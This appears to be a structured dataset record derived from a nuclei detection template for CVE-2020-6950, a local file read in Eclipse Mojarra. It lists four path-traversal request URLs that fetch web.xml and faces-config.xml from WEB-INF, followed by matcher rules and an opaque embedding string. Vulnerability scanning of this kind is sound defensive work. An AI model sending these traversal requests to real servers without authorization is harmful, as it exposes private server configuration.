# Slot: aefefb115a2d65f6
## Domain
security/nuclei/medium

## Invariant
Eclipse Mojarra - Local File Read

## Context
tags: cve, cve2020, mojarra, lfi, eclipse, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2020/CVE-2020-6950.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/javax.faces.resources/web.xml.jsf?loc=/../../WEB-INF', '{{BaseURL}}/javax.faces.resources/web.xml.jsf?con=/../../WEB-INF', '{{BaseURL}}/javax.faces.resources/faces-config.xml.jsf?loc=/../../WEB-INF', '{{BaseURL}}/javax.faces.resources/faces-config.xml.jsf?con=/../../WEB-INF']

## Gate
- dsl part=body values=['status_code == 200', 'contains(header, "application/xml")', 'contains_all(body, "<web-app", "<servlet>") || contains_all(body, "<faces-config", "</faces-config>")'] cond=and

## Embedding
9PX39ifi9gvv5BbyAQAH+/IO+fAaABUE+wwF/vXF/Oz7Bv8S+fn0Aw3/6Qjk4Q/6FAoOAQb/AvkQD/cP/ha9C/n8B+8DA+8UDxUWBwX79ufw/fj5CQ8JHyH28N4b/ugGG/wBf/ECBggSC/roEgcVDgT3/AEIAvMO/woN8BEABRcWFPoK5wD9DwHsCfP6AQL4AwTtCPvp+BjpDwn3EgP3FQ709jT05AAPDQcHBx75CwXnDPcj/g/1Hv4C9Pf//ujs8/ED7ffuA+4fGfYY5fDn9fn4+QUSD9UK9gccAOvz9pUH+wTt8P8HAPgYAfP48wEO++sLCPDwCg38KwgP4ggOD9kC/AQH/xcNBf7o/PAS9hzu9w8DDBTw8wX/8QcRAPIWAP/uDfECCvbnBBgP+gT2AwsJ+vcR+/YX9wL7+vYbAqf+DAUA/BTk7wwHD/P3GBoLChjq9vw7+u8KBBIFGgUEDQ7yAwL3EO4DEOz9+On67wLwDPf1/wgR/OPm/hjrGQDv

## Metadata
- source: marked
- severity: medium
